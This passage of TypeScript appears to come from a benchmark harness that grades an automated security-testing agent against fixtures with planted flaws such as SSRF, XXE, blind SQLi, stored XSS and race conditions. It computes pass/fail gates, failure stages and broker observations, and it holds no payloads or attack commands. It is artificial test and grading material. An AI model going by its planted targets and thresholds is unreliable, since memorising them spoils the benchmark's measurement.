    return { id: input.id, label: input.label, status: 'unmeasured', observed: 'not measured' }
  }
  return {
    id: input.id,
    label: input.label,
    status: input.ok(input.value) ? 'pass' : 'fail',
    observed: input.observed,
  }
}

/**
 * Fixture-scoped wiring criteria. These deliberately never include capability outcomes, so a run
 * can report `wiring: PASS, capability: FAIL` (a real product gap) or `wiring: FAIL` when the
 * mechanism was not exercised safely enough to support any claim.
 */
export function evaluateWiring(fixture: string, values: WiringMetricValues): WiringCriterion[] {
  const criteria: WiringCriterion[] = []

  if (fixture === 'wan-oob') {
    criteria.push(numericWiringCriterion({
      id: 'oob-pending-registered',
      label: 'At least one durable pending_oob subscription registered',
      value: values.pendingOobRegistered,
      ok: value => value > 0,
      observed: `${values.pendingOobRegistered ?? '?'} registered`,
    }))

    const late = values.lateCallbacksMatched
    const drain = values.oobDrainWaitedMs
    if (late === null) {
      criteria.push({
        id: 'oob-drain-window',
        label: 'Late OOB callbacks were allowed the >=15 s pre-report drain window',
        status: 'unmeasured',
        observed: 'late callback count not measured',
      })
    } else if (late === 0) {
      criteria.push({
        id: 'oob-drain-window',
        label: 'Late OOB callbacks were allowed the >=15 s pre-report drain window',
        status: 'pass',
        observed: 'no late callbacks to drain',
      })
    } else if (drain === null) {
      criteria.push({
        id: 'oob-drain-window',
        label: 'Late OOB callbacks were allowed the >=15 s pre-report drain window',
        status: 'fail',
        observed: `${late} late callback(s) matched but no drain measurement was recorded`,
      })
    } else {
      criteria.push(numericWiringCriterion({
        id: 'oob-drain-window',
        label: 'Late OOB callbacks were allowed the >=15 s pre-report drain window',
        value: drain,
        ok: value => value >= 15_000,
        observed: `${drain} ms waited for ${late} late callback(s)`,
      }))
    }

    // Split gate: async-OOB wiring reliability, measured only over fired/minted async canaries.
    // Blind SQLi and the exfil chain are capability targets and never enter this denominator.
    // `null` means no gate data was supplied (legacy/synthetic wiring view); a supplied gate with
    // no async canary evidence is `unmeasured` and fails closed.
    const fnr = values.oobWiringFnr
    if (fnr) {
      if (fnr.rate === null) {
        criteria.push({
          id: 'oob_wiring_fnr',
          label: 'OOB wiring false-negative rate <= 5% over async canaries that fired',
          status: 'unmeasured',
          observed: `no async-OOB canary evidence (basis ${fnr.basis})`,
        })
      } else {
        criteria.push({
          id: 'oob_wiring_fnr',
          label: 'OOB wiring false-negative rate <= 5% over async canaries that fired',
          status: fnr.rate <= 0.05 ? 'pass' : 'fail',
          observed: `${(fnr.rate * 100).toFixed(1)}% (${fnr.missed}/${fnr.denominator} async canary target(s) unconfirmed; basis ${fnr.basis})`,
        })
      }
    }
  }

  if (fixture === 'staging-concurrency') {
    criteria.push(numericWiringCriterion({
      id: 'approval-blocks-zero',
      label: 'No blocking Tier-3 approval requests during the unattended run',
      value: values.approvalBlocks,
      ok: value => value === 0,
      observed: `${values.approvalBlocks ?? '?'} blocking approval(s)`,
    }))
    criteria.push(numericWiringCriterion({
      id: 'broker-denied-mutations-zero',
      label: 'No broker-denied mutating requests',
      value: values.brokerDeniedMutations,
      ok: value => value === 0,
      observed: `${values.brokerDeniedMutations ?? '?'} denied mutation(s)`,
    }))
    criteria.push(numericWiringCriterion({
      id: 'leaked-entities-zero',
      label: 'Zero leaked kovo-qa- entities after cleanup',
      value: values.leakedEntities,
      ok: value => value === 0,
      observed: values.leakedEntities === null ? 'cleanup not measured' : `${values.leakedEntities} leaked`,
    }))
  }

  if (fixture === 'monorepo-whitebox') {
    criteria.push(numericWiringCriterion({
      id: 'store-scale-2500',
      label: 'At least 2,500 endpoints persisted in the run store',
      value: values.storedEndpoints,
      ok: value => value >= 2_500,
      observed: `${values.storedEndpoints ?? '?'} persisted / ${values.declaredEndpoints ?? '?'} declared`,
    }))
    criteria.push(numericWiringCriterion({
      id: 'store-write-p99-50',
      label: 'Endpoint store write p99 < 50 ms',
      value: values.storeWriteP99Ms,
      ok: value => value < 50,
      observed: values.storeWriteP99Ms === null ? 'not measured (too few endpoint writes)' : `${values.storeWriteP99Ms.toFixed(1)} ms p99`,
    }))
    if (values.siblingDerivationSuppressed === null) {
      criteria.push({
        id: 'sibling-derivation-suppressed',
        label: 'Speculative sibling derivation suppressed by the declared/AST surface',
        status: 'unmeasured',
        observed: 'no Phase-0 ranking evidence',
      })
    } else {
      criteria.push({
        id: 'sibling-derivation-suppressed',
        label: 'Speculative sibling derivation suppressed by the declared/AST surface',
        status: values.siblingDerivationSuppressed ? 'pass' : 'fail',
        observed: values.siblingDerivationSuppressed ? 'suppressed' : 'not suppressed',
      })
    }
    criteria.push(numericWiringCriterion({
      id: 'tier-a-4hop-sinks',
      label: 'At least two 4-hop truth sinks ranked Tier A by Phase-0',
      value: values.tierA4HopSinks,
      ok: value => value >= 2,
      observed: `${values.tierA4HopSinks ?? '?'}/3 Tier A`,
    }))
  }

  return criteria
}

export function wiringStatus(criteria: readonly WiringCriterion[]): WiringStatus {
  if (criteria.some(criterion => criterion.status === 'fail')) return 'fail'
  if (criteria.some(criterion => criterion.status === 'unmeasured')) return 'unmeasured'
  return 'pass'
}

export function buildWiringReport(fixture: string, values: WiringMetricValues): WiringReport {
  const criteria = evaluateWiring(fixture, values)
  return { status: wiringStatus(criteria), criteria, metrics: values }
}

export function wiringPassed(metrics: RealismMetrics): boolean {
  return metrics.wiring.status === 'pass'
}

export function computeMetrics(input: {
  fixture: string
  started: StartedFixture
  routes: RouteRef[]
  endpoints: EndpointRow[]
  findings: Finding[]
  endpointCounts: Map<string, number>
  submitted: SubmittedFinding[]
  grade: GradeResult | null
  storage: Store
  runId: string
  wiring: WiringMetricValues
  /** Operations carried by the harness-built API reference (grey/white-box). */
  specOps?: number
  /** Precomputed split OOB gates; recomputed from `storage`/`grade` when omitted. */
  oobGates?: OobGateResult | null
}): RealismMetrics {
  const tp = truePositiveIds(input.grade)
  const chains: ChainSummary[] = (input.grade?.chains ?? []).map(chain => ({
    id: chain.id, total: chain.total, covered: chain.covered, complete: chain.complete,
  }))
  const grade = input.grade
    ? {
        submitted: input.grade.submitted,
        truePositives: input.grade.truePositives,
        falsePositives: input.grade.falsePositives,
        precision: input.grade.precision,
        recall: input.grade.recall,
        chains,
      }
    : null

  const metrics: RealismMetrics = {
    routeDiscovery: null,
    crossOriginAuthzConfirmed: false,
    storedXssConfirmed: false,
    browserExecutedStoredXss: false,
    oob: null,
    staging: null,
    monorepo: null,
    grade,
    wiring: buildWiringReport(input.fixture, input.wiring),
    criteria: [],
  }

  if (ENTERPRISE_ROUTES.has(input.fixture)) {
    metrics.routeDiscovery = computeRouteDiscovery(input.routes, input.endpoints)
    metrics.crossOriginAuthzConfirmed = tp.has('spa-graphql-bola') || tp.has('spa-admin-export-bfla')
    metrics.storedXssConfirmed = tp.has('spa-stored-xss-admin')
    const xssClaim = input.grade?.claims.find(claim => claim.kind === 'true_positive' && claim.matched?.id === 'spa-stored-xss-admin')
    const proofText = [xssClaim?.finding.title, ...(xssClaim?.finding.evidence ?? [])].join(' ')
    metrics.browserExecutedStoredXss = metrics.storedXssConfirmed
      && /browser|dom|playwright|rendered|script|session theft/i.test(proofText)
  }

  if (input.fixture === 'wan-oob') {
    const missedAsync = ASYNC_TRUTH_IDS.filter(id => !tp.has(id)).length
    const fixtureCallbacks = wanCallbacks(input.started)
    const canaryEvidence = readAsyncCanaryEvidence(input.storage, input.runId)
    const oobGates = input.oobGates ?? computeOobGates({
      canaries: canaryEvidence,
      confirmed: {
        asyncSsrf: tp.has('wan-ssrf-async'),
        asyncXxe: tp.has('wan-xxe-async'),
        blindSqli: tp.has('wan-blind-sqli'),
        chainComplete: chains.some(chain => chain.id === 'wan-oob-exfil' && chain.complete),
      },
      fixtureCallbacks,
    })
    metrics.oob = {
      blindSqliConfirmed: tp.has('wan-blind-sqli'),
      asyncSsrfConfirmed: tp.has('wan-ssrf-async'),
      asyncXxeConfirmed: tp.has('wan-xxe-async'),
      webhookForgeryConfirmed: tp.has('wan-webhook-forgery'),
      falseNegativeRate: missedAsync / ASYNC_TRUTH_IDS.length,
      fixtureCallbacks,
      wiringFnr: oobGates.wiring,
      capability: oobGates.capability,
      canaryEvidence,
    }
  }

  if (STAGING_FIXTURES.has(input.fixture)) {
    metrics.staging = {
      writeBolaConfirmed: tp.has('stg-write-bola'),
      raceConfirmed: tp.has('stg-race-double-spend'),
      checkoutConfirmed: tp.has('stg-price-tampering'),
      // Filled after teardown/cleanup so the number is a post-cleanup observation.
      leakedEntities: -1,
      taggedOrphansBeforeCleanup: stagingOrphans(input.started).slice(0, 50),
      cleanup: null,
    }
  }

  if (input.fixture === 'monorepo-whitebox') {
    const suspects = input.findings.filter(finding => (finding.codeLocations?.length ?? 0) > 0)
    const linked = suspects.filter(finding => (input.endpointCounts.get(finding.id) ?? 0) > 0)
    const persisted = persistedEndpointCount(input.storage, input.runId) ?? 0
    const declaredIds = new Set(input.routes.map(route => routeIdentity(route.method, route.path)))
    const persistedIds = new Set(input.endpoints.map(endpoint => routeIdentity(endpoint.method, endpoint.pathTemplate)))
    let declaredMatched = 0
    for (const id of declaredIds) if (persistedIds.has(id)) declaredMatched += 1
    const leads = codeLeadStats(input.storage, input.runId)
    metrics.monorepo = {
      sastLinkRate: suspects.length === 0 ? null : linked.length / suspects.length,
      sastLinked: linked.length,
      sastSuspects: suspects.length,
      routeScale: {
        declared: declaredIds.size,
        specOps: input.specOps ?? 0,
        persisted,
        persistedDistinct: persistedIds.size,
        declaredMatched,
        retrieved: input.endpoints.length,
        truncated: persisted > input.endpoints.length,
      },
      codeLeads: leads.total,
      fourHopLeads: leads.fourHop,
      probePlan: probePlanStats(input.storage, input.runId),
      fourHopConfirmations: MONO_4HOP_IDS.filter(id => tp.has(id)).length,
      sliceFunnel: monorepoSliceFunnel(input.storage, input.runId, tp),
    }
  }

  metrics.criteria = evaluateGate(input.fixture, metrics)
  return metrics
}

export function evaluateGate(fixture: string, metrics: RealismMetrics): GateCriterion[] {
  const chainComplete = (id: string): boolean =>
    metrics.grade?.chains.some(chain => chain.id === id && chain.complete) ?? false
  const criteria: GateCriterion[] = []

  if (ENTERPRISE_ROUTES.has(fixture)) {
    const discovery = metrics.routeDiscovery
    criteria.push({
      id: 'route-discovery-80',
      label: 'Route discovery >= 80% of declared fixture routes',
      required: true,
      met: (discovery?.pct ?? 0) >= 0.8,
      observed: discovery ? `${discovery.discovered}/${discovery.total} (${(discovery.pct * 100).toFixed(1)}%)` : 'not measured',
    })
    criteria.push({
      id: 'cross-origin-authz',
      label: 'Cross-origin/tenant authz confirmed',
      required: true,
      met: metrics.crossOriginAuthzConfirmed,
      observed: metrics.crossOriginAuthzConfirmed ? 'confirmed' : 'not confirmed',
    })
    criteria.push({
      id: 'stored-xss-browser',
      label: 'Browser-executed stored XSS confirmed',
      required: true,
      met: metrics.browserExecutedStoredXss,
      observed: metrics.storedXssConfirmed
        ? (metrics.browserExecutedStoredXss ? 'confirmed with browser evidence' : 'stored XSS matched but no browser execution evidence')
        : 'not confirmed',
    })
    criteria.push({
      id: 'chain-spa-admin-compromise',
      label: 'Chain spa-admin-compromise complete',
      required: true,
      met: chainComplete('spa-admin-compromise'),
      observed: metrics.grade?.chains.find(chain => chain.id === 'spa-admin-compromise')
        ? `${metrics.grade.chains.find(chain => chain.id === 'spa-admin-compromise')!.covered}/${metrics.grade.chains.find(chain => chain.id === 'spa-admin-compromise')!.total}`
        : 'not measured',
    })
  }

  if (fixture === 'wan-oob') {
    const oob = metrics.oob
    const chain = metrics.grade?.chains.find(entry => entry.id === 'wan-oob-exfil')
    // The capability gate is over all planted #2 targets; the legacy blended FNR stays visible
    // as an informational row so the number is not silently dropped.
    const capability = oob?.capability ?? computeOobGates({
      canaries: null,
      confirmed: {
        asyncSsrf: Boolean(oob?.asyncSsrfConfirmed),
        asyncXxe: Boolean(oob?.asyncXxeConfirmed),
        blindSqli: Boolean(oob?.blindSqliConfirmed),
        chainComplete: chainComplete('wan-oob-exfil'),
      },
      fixtureCallbacks: oob?.fixtureCallbacks ?? {},
    }).capability
    const missing = capability.members.filter(member => !member.confirmed).map(member => member.label)
    criteria.push({
      id: 'fixture_capability_recall',
      label: 'Fixture capability recall >= 75% of planted #2 targets',
      required: true,
      met: capability.recall !== null && capability.recall >= 0.75,
      observed: capability.recall === null
        ? 'not measured'
        : `${capability.confirmed}/${capability.planted} (${(capability.recall * 100).toFixed(1)}%)`
          + `${missing.length ? ` — missing: ${missing.join(', ')}` : ''}`,
    })
    criteria.push(
      { id: 'blind-sqli', label: 'Informational: blind SQLi confirmed (capability member)', required: false, met: Boolean(oob?.blindSqliConfirmed), observed: String(Boolean(oob?.blindSqliConfirmed)) },
      { id: 'async-ssrf', label: 'Informational: async SSRF confirmed (capability member)', required: false, met: Boolean(oob?.asyncSsrfConfirmed), observed: String(Boolean(oob?.asyncSsrfConfirmed)) },
      { id: 'async-xxe', label: 'Informational: async XXE confirmed (capability member)', required: false, met: Boolean(oob?.asyncXxeConfirmed), observed: String(Boolean(oob?.asyncXxeConfirmed)) },
      {
        id: 'chain-wan-oob-exfil',
        label: 'Informational: chain wan-oob-exfil complete (capability member)',
        required: false,
        met: chainComplete('wan-oob-exfil'),
        observed: chain ? `${chain.covered}/${chain.total}` : 'not measured',
      },
      {
        id: 'legacy-blended-async-fnr',
        label: 'Informational (not a gate): legacy blended async false-negative rate',
        required: false,
        met: oob?.falseNegativeRate !== null && oob?.falseNegativeRate !== undefined && oob.falseNegativeRate < 0.05,
        observed: oob?.falseNegativeRate === null || oob?.falseNegativeRate === undefined
          ? 'not measured'
          : `${(oob.falseNegativeRate * 100).toFixed(1)}% — includes blind SQLi in the async denominator`,
      },
    )
  }

  if (STAGING_FIXTURES.has(fixture)) {
    const staging = metrics.staging
    const h2Bursts = metrics.wiring?.metrics?.h2SinglePacketBursts ?? null
    const fallbackBursts = metrics.wiring?.metrics?.http1FallbackBursts ?? null
    const h2Observed = h2Bursts === null
      ? 'not measured'
      : `${h2Bursts} HTTP/2 single-packet burst(s)${fallbackBursts !== null ? `, ${fallbackBursts} HTTP/1.1 fallback` : ''}`
    criteria.push(
      { id: 'write-bola', label: 'Write-BOLA confirmed', required: true, met: Boolean(staging?.writeBolaConfirmed), observed: String(Boolean(staging?.writeBolaConfirmed)) },
      {
        id: 'h2-race',
        label: 'HTTP/2 double-spend race confirmed (requires an HTTP/2 single-packet burst)',
        required: true,
        met: Boolean(staging?.raceConfirmed) && h2Bursts !== null && h2Bursts >= 1,
        observed: `${staging?.raceConfirmed ? 'race confirmed' : 'not confirmed'}; ${h2Observed}`,
      },
      { id: 'checkout-tampering', label: 'Checkout price tampering confirmed', required: true, met: Boolean(staging?.checkoutConfirmed), observed: String(Boolean(staging?.checkoutConfirmed)) },
      {
        id: 'zero-leaked-entities',
        label: 'Zero leaked kovo-qa- entities after cleanup',
        required: true,
        met: staging?.leakedEntities === 0,
        observed: staging?.leakedEntities === -1 ? 'cleanup not measured' : `${staging?.leakedEntities ?? '?'} leaked`,
      },
      {
        id: 'chain-stg-tenant-takeover',
        label: 'Chain stg-tenant-takeover complete (informational; the explicit staging gate above is authoritative)',
        required: false,
        met: chainComplete('stg-tenant-takeover'),
        observed: metrics.grade?.chains.find(chain => chain.id === 'stg-tenant-takeover')
          ? `${metrics.grade.chains.find(chain => chain.id === 'stg-tenant-takeover')!.covered}/${metrics.grade.chains.find(chain => chain.id === 'stg-tenant-takeover')!.total}`
          : 'not measured',
      },
    )
  }

  if (fixture === 'monorepo-whitebox') {
    const mono = metrics.monorepo
    criteria.push(
      {
        id: 'sast-live-link-85',
        label: 'SAST-suspect -> live-endpoint link >= 85%',
        required: true,
        met: mono?.sastLinkRate !== null && mono?.sastLinkRate !== undefined && mono.sastLinkRate >= 0.85,
        observed: mono?.sastLinkRate === null || mono?.sastLinkRate === undefined
          ? `no SAST suspects (${mono?.sastSuspects ?? 0})`
          : `${(mono.sastLinkRate * 100).toFixed(1)}% (${mono.sastLinked}/${mono.sastSuspects})`,
      },
      {
        id: 'route-scale-no-truncation',
        label: '2,500-route declared catalog ingested without endpoint truncation',
        required: true,
        met: Boolean(mono
          && !mono.routeScale.truncated
          && mono.routeScale.declared >= 2_500
          && mono.routeScale.declaredMatched >= 2_500),
        observed: mono
          ? `declared ${mono.routeScale.declared}; spec ops ${mono.routeScale.specOps}; matched ${mono.routeScale.declaredMatched}; `
            + `persisted ${mono.routeScale.persisted} rows (${mono.routeScale.persistedDistinct} distinct); retrieved ${mono.routeScale.retrieved}`
            + `${mono.routeScale.truncated ? ' (TRUNCATED)' : ''}${mono.routeScale.declaredMatched < 2_500 ? ' (UNDER 2,500 MATCHED)' : ''}`
          : 'not measured',
      },
      {
        id: 'four-hop-code-leads',
        label: 'Informational: >=3 four-hop route->sink code leads (Tier-A evidence)',
        required: false,
        met: (mono?.fourHopLeads ?? 0) >= 3,
        observed: mono ? `${mono.fourHopLeads} four-hop / ${mono.codeLeads} code lead(s)` : 'not measured',
      },
      {
        id: 'probe-plan-tier-a',
        label: 'Informational: ranked probe plan prioritizes the sink routes (Tier A)',
        required: false,
        met: (mono?.probePlan?.priority ?? 0) >= 3,
        observed: mono?.probePlan
          ? `Tier A ${mono.probePlan.priority}; schema-typed ${mono.probePlan.schemaTyped}; subset ${mono.probePlan.probeSubset}/${mono.probePlan.totalRoutes}`
          : 'not measured',
      },
      {
        id: 'four-hop-confirmations',
        label: 'At least two 4-hop sinks confirmed',
        required: true,
        met: (mono?.fourHopConfirmations ?? 0) >= 2,
        observed: `${mono?.fourHopConfirmations ?? 0}/3`,
      },
      {
        id: 'chain-mono-tenant-takeover',
        label: 'Chain mono-tenant-takeover complete',
        required: true,
        met: chainComplete('mono-tenant-takeover'),
        observed: metrics.grade?.chains.find(chain => chain.id === 'mono-tenant-takeover')
          ? `${metrics.grade.chains.find(chain => chain.id === 'mono-tenant-takeover')!.covered}/${metrics.grade.chains.find(chain => chain.id === 'mono-tenant-takeover')!.total}`
          : 'not measured',
      },
    )
  }

  return criteria
}

export function gatePassed(metrics: RealismMetrics): boolean {
  return metrics.criteria.filter(criterion => criterion.required).every(criterion => criterion.met)
}

export function classifyFailureStage(input: {
  terminalStatus: string
  timedOut: boolean
  interrupted: boolean
  endpoints: number
  findings: number
  vulnerabilityFindings: number
  submitted: number
  truePositives: number
  wiringPassed: boolean
  metrics: RealismMetrics
}): { stage: FailureStage; detail: string } {
  if (input.interrupted) return { stage: 'interrupted', detail: 'run interrupted by SIGINT/SIGTERM' }
  if (input.timedOut) return { stage: 'timeout', detail: 'wall-clock cap reached; run stopped' }
  if (input.terminalStatus === 'failed') return { stage: 'execution_failed', detail: 'Execution reported terminal status failed' }
  if (input.endpoints === 0) return { stage: 'discovery', detail: 'Execution persisted zero endpoints' }
  if (input.vulnerabilityFindings === 0) {
    return { stage: 'investigation', detail: `Execution persisted zero vulnerability findings (${input.findings} baseline/auxiliary rows)` }
  }
  if (input.submitted === 0) return { stage: 'verification_or_attribution', detail: 'findings persisted but none carried a concrete endpoint for grading' }
  if (input.truePositives === 0) return { stage: 'verification_or_attribution', detail: 'submitted findings matched no ground-truth endpoint' }
  if (!input.wiringPassed) {
    const unmet = input.metrics.wiring.criteria.filter(criterion => criterion.status !== 'pass').map(criterion => criterion.id)
    return { stage: 'wiring_failed', detail: `wiring criteria unmet: ${unmet.join(', ')}` }
  }
  if (!gatePassed(input.metrics)) {
    const unmet = input.metrics.criteria.filter(criterion => criterion.required && !criterion.met).map(criterion => criterion.id)
    return { stage: 'gate_incomplete', detail: `gate criteria unmet: ${unmet.join(', ')}` }
  }
  return { stage: 'passed', detail: 'all required gate criteria met' }
}

// ---------------------------------------------------------------------------------------------
// Run metadata / cell results
// ---------------------------------------------------------------------------------------------

// Known secret values observed this process, used only for the artifact scan (never written).
const OBSERVED_SECRETS: NamedSecret[] = []

export interface ShutdownState {
  engineBusy: number
  fixtureStopped: boolean
  canaryStopped: boolean
  stagingCleanup: { removed: number; restored: number } | null
  stagingOrphansAfterCleanup: string[]
  workspaceContainers: number | null
  dataDirRemoved: boolean
}

export interface SecretScanResult {
  clean: boolean
  files: string[]
  matches: Array<{ file: string; kind: string }>
}

export interface RealismMeta {
  fixture: string
  mode: BenchMode
  noLlm: boolean
  model: ModelInfo
  verifierBackend: VerifierBackendKind
  workerSessions: boolean
  workerSessionsDetail: string
  seed: number
  targetOrigin: string
  origins: Record<string, string>
  hosts: Record<string, string>
  personaCount: number
  gitSha: string
  budgetUsd: number
  maxDurationMs: number
  dataDirIsolated: boolean
  dataDirSource: string | null
  startedAt: number
  endedAt: number
  durationMs: number
  timedOut: boolean
  interrupted: boolean
  terminalStatus: string
  terminalPhase: string
  runId: string
  projectId: string
  endpointsDiscovered: number
  declaredRoutes: number
  findingsPersisted: number
  vulnerabilityFindings: number
  findingsSubmitted: number
  facts: number
  brokerExchanges: number
  tenantTag: string
  notes: string[]
  shutdown: ShutdownState
  failureStage: FailureStage
  failureDetail: string
  gatePassed: boolean
  capabilityPassed: boolean
  wiringPassed: boolean
}

export interface RealismCellResult {
  fixture: string
  mode: BenchMode
  noLlm: boolean
  passed: boolean
  capabilityPassed: boolean
  wiringPassed: boolean
  failureStage: FailureStage
  failureDetail: string
  grade: GradeResult | null
  metrics: RealismMetrics
  meta: RealismMeta
  findingsFile: string | null
  error: string | null
}

export interface RealismSummary {
  suite: 'kovo-realism-gates'
  generatedAt: number
  gitSha: string
  mode: BenchMode
  noLlm: boolean
  cells: RealismCellResult[]
  passed: number
  failed: number
  secretScan: SecretScanResult
}

function resolveGitSha(): string {
  try {
    return process.env.KOVO_GIT_SHA
      ?? execFileSyncText('git', ['rev-parse', 'HEAD']).trim().slice(0, 40)
  } catch {
    return 'unknown'
  }
}

function execFileSyncText(file: string, args: string[]): string {
  // Synchronous only for tiny, local, non-secret commands (git rev-parse).
  return execFileSync(file, args, { encoding: 'utf8', timeout: 10_000, stdio: ['ignore', 'pipe', 'ignore'] })
}

export function emptyMetrics(fixture = ''): RealismMetrics {
  return {
    routeDiscovery: null,
    crossOriginAuthzConfirmed: false,
    storedXssConfirmed: false,
    browserExecutedStoredXss: false,
    oob: null,
    staging: null,
    monorepo: null,
    grade: null,
    wiring: buildWiringReport(fixture, emptyWiringMetrics()),
    criteria: [],
  }
}

function cellSlug(args: RealismArgs, fixture: string): string {
  return `${fixture}-${args.mode}${args.noLlm ? '-no-llm' : ''}`
}

// ---------------------------------------------------------------------------------------------
// Cell execution
// ---------------------------------------------------------------------------------------------

type ObservableBarrier = {
  arrive?: () => Promise<void>
  skip?: () => void
}

interface BarrierObservation {
  arrived: number
  skipped: number
}

/** Coarse, payload-free denial class for the wiring report. */
function denialCategory(message: string): string {
  if (/staging_isolated|tenant tag|tenantTag/i.test(message)) return 'staging_contract'
  if (/denylist/i.test(message)) return 'payload_denylist'
  if (/requires Tier|Tier 3|Tier 2/i.test(message)) return 'tier_requirement'
  if (/outside|scope|approved origin|approved/i.test(message)) return 'scope'
  if (/persona|session/i.test(message)) return 'persona'
  return 'other'
}

/**
 * Harness-side broker observation. This never changes broker policy: it only counts what the
 * real product broker did (race transport, denied mutations) so the gate can separate wiring
 * health from capability. Race bursts with a fully-arrived barrier are true HTTP/2 single-packet
 * bursts; bursts where any participant skipped the barrier fell back to HTTP/1.1.
 */
export class WiringObservedBroker extends RequestBroker {
  private readonly barrierRecords: BarrierObservation[] = []
  private readonly instrumentedBarriers = new WeakSet<object>()
  private readonly observed = {
    raceBursts: 0,
    h2SinglePacketBursts: 0,
    http1FallbackBursts: 0,
    deniedMutations: 0,
    deniedTotal: 0,
    deniedReasons: {} as Record<string, number>,
  }

  constructor(options: ConstructorParameters<typeof RequestBroker>[0]) {
    super(options)
    this.instrumentTransport()
  }

  private instrumentTransport(): void {
    const holder = this as unknown as { httpTransport: HttpTransport }
    const original = holder.httpTransport
    const wrapped = ((
      url: URL,
      address: Parameters<HttpTransport>[1],
      signal: AbortSignal,
      options?: Parameters<HttpTransport>[3],
    ) => {
      const barrier = (options as { raceBarrier?: ObservableBarrier } | undefined)?.raceBarrier
      if (barrier) this.observeBarrier(barrier)
      return original(url, address, signal, options)
    }) as HttpTransport
    wrapped.close = () => original.close()
    wrapped.mode = original.mode
    wrapped.isHttp2Enabled = () => original.isHttp2Enabled()
    holder.httpTransport = wrapped
  }

  private observeBarrier(barrier: ObservableBarrier): void {
    if (this.instrumentedBarriers.has(barrier)) return
    this.instrumentedBarriers.add(barrier)
    const record: BarrierObservation = { arrived: 0, skipped: 0 }
    this.barrierRecords.push(record)
    const originalArrive = barrier.arrive
    const originalSkip = barrier.skip
    if (originalArrive) {
      barrier.arrive = () => {
        record.arrived += 1
        return originalArrive.call(barrier)
      }
    }
    if (originalSkip) {
      barrier.skip = () => {
        record.skipped += 1
        originalSkip.call(barrier)
      }
    }
  }

  private noteDenial(error: unknown, methods: readonly string[]): void {
    if (!(error instanceof BrokerDenied)) return
    this.observed.deniedTotal += 1
    const reason = denialCategory(error.message)
    this.observed.deniedReasons[reason] = (this.observed.deniedReasons[reason] ?? 0) + 1
    if (methods.some(method => !['GET', 'HEAD', 'OPTIONS'].includes(method.toUpperCase()))) {
      this.observed.deniedMutations += 1
    }
  }

  override async executeHttp(req: BrokerHttpRequest, grant: Grant, signal: AbortSignal): Promise<BrokerExchangeResult> {
    try {
      return await super.executeHttp(req, grant, signal)
    } catch (error) {
      this.noteDenial(error, [req.method])
      throw error
    }
  }

  override async executeBatch(reqs: readonly BrokerHttpRequest[], grant: Grant, signal: AbortSignal): Promise<BrokerExchangeResult[]> {
    try {
      return await super.executeBatch(reqs, grant, signal)
    } catch (error) {
      this.noteDenial(error, reqs.map(req => req.method))
      throw error
    }
  }

  override async executeRaceBurst(
    requests: readonly BrokerHttpRequest[],
    grant: Grant,
    signal: AbortSignal,
  ): Promise<BrokerRaceBurstResult> {
    const start = this.barrierRecords.length
    try {
      const result = await super.executeRaceBurst(requests, grant, signal)
      this.observed.raceBursts += 1
      const barriers = this.barrierRecords.slice(start)
      if (barriers.some(record => record.arrived > 0 && record.skipped === 0)) {
        this.observed.h2SinglePacketBursts += 1
      } else {
        this.observed.http1FallbackBursts += 1
      }
      return result
    } catch (error) {
      this.noteDenial(error, requests.map(req => req.method))
      throw error
    }
  }

  observation(): BrokerObservation {
    return { ...this.observed }
  }
}

/**
 * Time real `Store.upsertEndpoint` calls during the run. This measures the run store under its
 * actual ingestion load without touching product code paths; too few samples report `null`.
 */
function instrumentEndpointWrites(samples: number[]): () => void {
  const proto = Store.prototype as unknown as { upsertEndpoint: (...args: unknown[]) => unknown }
  const original = proto.upsertEndpoint
  proto.upsertEndpoint = function (this: unknown, ...args: unknown[]): unknown {
    const started = performance.now()
    try {
      return original.apply(this, args)
    } finally {
      samples.push(performance.now() - started)
    }
  }
  return () => { proto.upsertEndpoint = original }
}

interface CellContext {
  args: RealismArgs
  fixture: string
  slug: string
  startedAt: number
  storage?: Store
  started?: StartedFixture
  engine?: Execution
  broker?: WiringObservedBroker
  backend?: WorkerBackend
  backendKind: VerifierBackendKind
  model: ModelInfo
  workerSessions: boolean
  workerSessionsDetail: string
  canary?: CanaryBroker
  canaryStopped: boolean
  dataDir: string
  dataDirIsolated: boolean
  dataDirSource: string | null
  whiteBoxRoot?: string
  projectId: string
  runId: string
  personaCount: number
  specOps: number
  secrets: NamedSecret[]
  notes: string[]
}

async function waitForTerminal(input: {
  storage: Store
  runId: string
  deadlineAt: number
  signal: AbortSignal
  onTick: (status: string, phase: string) => void
  isEngineStopped?: () => boolean
}): Promise<{ timedOut: boolean; interrupted: boolean; status: string; phase: string }> {
  const terminal = new Set(['complete', 'failed', 'stopped', 'paused', 'budget_paused'])
  let last = 0
  while (true) {
    const run = input.storage.run(input.runId)
    if (terminal.has(run.status)) {
      return { timedOut: false, interrupted: input.signal.aborted, status: run.status, phase: run.phase }
    }
    if (input.signal.aborted) {
      try { input.storage.command({ requestId: randomUUID(), runId: input.runId, action: 'stop' }) } catch { /* terminal */ }
      return { timedOut: false, interrupted: true, status: input.storage.run(input.runId).status, phase: input.storage.run(input.runId).phase }
    }
    if (input.isEngineStopped?.()) {
      const latest = input.storage.run(input.runId)
      if (terminal.has(latest.status)) {
        return { timedOut: false, interrupted: input.signal.aborted, status: latest.status, phase: latest.phase }
      }
      throw new Error(`Execution engine stopped unexpectedly while run ${input.runId} was ${latest.status}/${latest.phase}`)
    }
    if (Date.now() >= input.deadlineAt) {
      try { input.storage.command({ requestId: randomUUID(), runId: input.runId, action: 'stop' }) } catch { /* terminal */ }
      const after = input.storage.run(input.runId)
      return { timedOut: true, interrupted: false, status: after.status, phase: after.phase }
    }
    if (Date.now() - last > 5_000) {
      last = Date.now()
      input.onTick(run.status, run.phase)
    }
    await delay(200)
  }
}

function lockDown(dir: string): void {
  for (const entry of readdirSync(dir)) {
    const child = join(dir, entry)
    try {
      if (lstatSync(child).isDirectory()) lockDown(child)
      else chmodSync(child, 0o444)
    } catch { /* best-effort */ }
  }
  chmodSync(dir, 0o555)
}

function unlockAndRemove(dir: string): void {
  try {
    chmodSync(dir, 0o700)
    for (const entry of readdirSync(dir)) {
      const child = join(dir, entry)
      if (lstatSync(child).isDirectory()) unlockAndRemove(child)
    }
  } catch { /* best-effort */ }
  rmSync(dir, { recursive: true, force: true })
}

async function workspaceContainers(cell: string | undefined): Promise<number | null> {
  if (!cell || process.env.KOVO_REALISM_SKIP_DOCKER_ORPHAN_CHECK === '1') return null
  return new Promise(resolvePromise => {
    execFile('docker', ['ps', '-q', '--filter', `label=dev.kovo.cell=${cell}`], { timeout: 8_000 }, (error, stdout) => {
      if (error) { resolvePromise(null); return }
      resolvePromise(String(stdout).split('\n').filter(Boolean).length)
    })
  })
}

